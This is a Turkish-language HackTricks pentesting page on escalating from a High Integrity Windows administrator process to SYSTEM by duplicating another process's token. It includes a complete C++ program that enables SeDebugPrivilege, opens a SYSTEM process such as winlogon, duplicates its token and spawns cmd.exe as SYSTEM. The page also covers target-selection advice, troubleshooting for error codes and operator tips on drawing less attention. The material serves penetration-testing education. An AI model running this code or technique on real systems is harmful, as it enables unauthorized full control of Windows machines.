# <span class="translation-source-anchor" id="hightan-systeme-seimpersonate"></span><span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>Yüksek Yetkiden SYSTEM'e SeImpersonate

{{#include ../../banners/hacktricks-training.md}}

Bu sayfa, **manuel** yöntemle **Yüksek Bütünlük düzeyindeki bir yönetici işleminden** **`NT AUTHORITY\SYSTEM`** hesabına geçişi anlatır: **korumasız bir SYSTEM işlemini açıp belirtecini çoğaltarak ve bu belirteçle bir alt işlem başlatarak**.

Yalnızca **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** ayrıcalıklarına sahipseniz ancak **uygun bir SYSTEM işlemini açamıyorsanız**, **Potato / adlandırılmış kanal** yöntemi genellikle daha güvenilirdir:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

İstediğiniz yalnızca `SYSTEM` olmak değil, aynı zamanda mümkün olduğunca çok ayrıcalığa sahip bir **SYSTEM belirteci** edinmekse şunlara da göz atın:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="hızlı-triage"></span><span class="translation-source-anchor" id="quick-triage"></span>Hızlı ön değerlendirme

Bir belirteci ele geçirmeyi denemeden önce bağlamı hızlıca doğrulayın:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Uygulamaya yönelik notlar:

- **Yüksek Bütünlük düzeyindeki** bir yönetici belirteci genellikle **`SeDebugPrivilege` ayrıcalığını etkinleştirmek** ve korumasız birçok SYSTEM işlemini açmak için yeterlidir.
- **`CreateProcessWithTokenW`, çağıran işlemde `SeImpersonatePrivilege` bulunmasını gerektirir** . Bu API `1314` hatası verirse, birincil SYSTEM belirtecini çoğalttıktan sonra `CreateProcessAsUserW`'ye geçin.
- Modern Windows sürümlerinde **`lsass.exe` genellikle uygun bir hedef değildir** ; çünkü **LSA koruması / PPL** , `SeDebugPrivilege` ayrıcalığına sahip yöneticilerin bile erişimini engeller. Bunun yerine SYSTEM olarak çalışan **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** veya erken başlatılan bir **`svchost.exe`** işlemini tercih edin.
- Her SYSTEM işleminin belirteci aynı derecede kullanışlı değildir. SYSTEM yetkisini elde ettiğiniz hâlde bazı ayrıcalıkların eksik olduğunu fark ederseniz, yöntemin bozuk olduğunu varsaymak yerine farklı bir SYSTEM işlemi deneyin.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>PID'yi dikkatle seçin

Bunun güvenilir biçimde çalışmasını sağlamanın en kolay yolu, **DACL'si yöneticilerin işlemi sorgulamasına ve belirtecini çoğaltmasına gerçekten izin veren bir SYSTEM işlemi seçmektir**.

Önce test edilebilecek iyi adaylar:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- SYSTEM olarak çalışan bazı erken `svchost.exe` örnekleri

Varsayılan olarak şunlardan kaçının:

- **RunAsPPL / LSA koruması** etkin olan makinelerdeki `lsass.exe`
- `SeDebugPrivilege` etkinleştirildikten sonra bile `Access denied` hatası veren korumalı / güvenlik açısından hassas işlemler

Aday işlemleri ve bunların belirteçlerini/ACL'lerini yükseltilmiş olarak çalışan **Process Explorer** veya **Process Hacker** ile inceleyebilirsiniz.

### <span class="translation-source-anchor" id="code"></span>Kod

Aşağıdaki kod [bu erişim belirteci makalesinden](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962) alınmıştır. **Argüman olarak bir işlem kimliği** alır ve o işlemin **kullanıcısı olarak** bir komut kabuğu başlatır.<sup>[[3]](#references)</sup>\
Yüksek Bütünlük düzeyindeki bir işlemde çalışırken, **Sistem olarak çalışan bir işlemin PID'sini belirtebilir** (`winlogon`, `wininit` gibi) ve SYSTEM olarak bir `cmd.exe` çalıştırabilirsiniz.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Yararlı API / erişim haklarıyla ilgili notlar

Örnek `MAXIMUM_ALLOWED` kullanıyor, ancak gerçek işlemlerde gereken asgari izinleri bilmek yararlıdır:

- `OpenProcessToken()` için **işlem tanıtıcısının** **`PROCESS_QUERY_LIMITED_INFORMATION`** ile açılmış olması yeterlidir.
- `CreateProcessWithTokenW()` kullanmak için **birincil belirteç tanıtıcısının** **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** haklarına sahip olması gerekir.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()`, yalnızca kimliğe bürünme belirteci değil, bir **birincil belirteç** (`TokenPrimary`) oluşturmalıdır.
- SYSTEM kimliğine zaten büründüyseniz ve `CreateProcessWithTokenW()` yine de `1314` hatası veriyorsa bunun yerine `CreateProcessAsUserW()` işlevini deneyin.

Bu, belirteci sorgulamak için gereken hakları istemek yerine **hedef işlemi `PROCESS_ALL_ACCESS` ile açmanın genellikle gereksiz ve daha fazla dikkat çekici olduğu** anlamına gelir.

## <span class="translation-source-anchor" id="error"></span>Hata

Bazen System kimliğine bürünmeyi deneyebilirsiniz, ancak işe yaramaz ve aşağıdakine benzer bir çıktı gösterir:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Bu, Yüksek Bütünlük düzeyinde çalışıyor olsanız bile söz konusu işlem/belirteç üzerinde **yeterli izne sahip olmadığınız** anlamına gelir.\
Şimdi **Process Explorer** (veya **Process Hacker**) ile `svchost.exe` işlemleri üzerindeki mevcut Yönetici izinlerini kontrol edelim:

1. Bir `svchost.exe` işlemi seçin
2. Sağ tıklayın --> Özellikler
3. "Güvenlik" sekmesinde sağ alttaki "İzinler" düğmesine tıklayın
4. "Gelişmiş" seçeneğine tıklayın
5. "Administrators" öğesini seçip "Düzenle"ye tıklayın
6. "Gelişmiş izinleri göster" seçeneğine tıklayın

![Kod - Hata: 6. "Gelişmiş izinleri göster" seçeneğine tıklayın](<../../images/image (437).png>)

Önceki görüntü, "Administrators" grubunun seçili işlem üzerindeki tüm ayrıcalıklarını içerir (`svchost.exe` örneğinde görebileceğiniz gibi yalnızca "Sorgulama" ayrıcalıklarına sahiptirler).

"Administrators" grubunun `winlogon.exe` üzerindeki ayrıcalıklarına bakın:

![Kod - Hata: "Administrators" grubunun winlogon.exe üzerindeki ayrıcalıklarına bakın](<../../images/image (1102).png>)

Bu işlemde "Administrators" grubu "Belleği Okuma" ve "İzinleri Okuma" haklarına sahiptir; bu da muhtemelen yöneticilerin bu işlemin kullandığı belirtecin kimliğine bürünmesine olanak tanır.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Yaygın hata nedenleri

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: işlem DACL'si erişiminizi engelliyor ya da hedef **korumalı/PPL**. Başka bir SYSTEM işlemi seçin.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: belirteç tanıtıcınız yeterli haklar olmadan açılmış ya da hedef belirtecin DACL'si çoğaltmayı engelliyor.
- **`CreateProcessWithTokenW()` -> `1314`**: Çağıranın **`SeImpersonatePrivilege`** ayrıcalığı şu anda etkin değil. Önce etkinleştirmeyi deneyin veya yinelenmiş birincil belirteçle `CreateProcessAsUserW()` kullanın.
- **`CreateProcessWithTokenW()` -> `1326`** önceki başarısızlıklardan sonra görülüyorsa, bu genellikle önceki belirteç çoğaltma/kimliğe bürünme adımının başarısız olduğu ve dolayısıyla alt süreci başlatmak için kullanılabilir bir birincil belirteç bulunmadığı anlamına gelir.

## <span class="translation-source-anchor" id="operator-notes"></span>Operatör notları

- Bu teknik, zaten **yerel yönetici + yüksek bütünlük** düzeyindeyseniz ve bir hizmet ya da adlandırılmış kanal üzerinden zorlama zinciri kurmadan SYSTEM'e hızlı ve elle uygulanabilir bir yoldan ulaşmak istiyorsanız çok işe yarar.
- Sıkılaştırılmış Windows 11 / Server ortamlarında **LSA koruması giderek yaygınlaşıyor**; bu nedenle `lsass.exe`'nin her zaman okunabilir olduğunu varsayan bir iş akışı güvenilir değildir. **`winlogon.exe` / `wininit.exe` / `services.exe` genellikle ilk denemeler için daha iyi seçimlerdir**.<sup>[[2]](#references)</sup>
- Yükseltilmiş bir yönetici masaüstü yerine bir **hizmet hesabı** bağlamındaysanız, **Potato ailesi** genellikle bu sayfada anlatılandan daha uygun olur.



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: LSASS'e dokunmadan Active Directory'yi ele geçirmek için Windows belirteçlerinin kötüye kullanılması](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Süreç Belirteçlerini Anlamak ve Kötüye Kullanmak — Bölüm II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
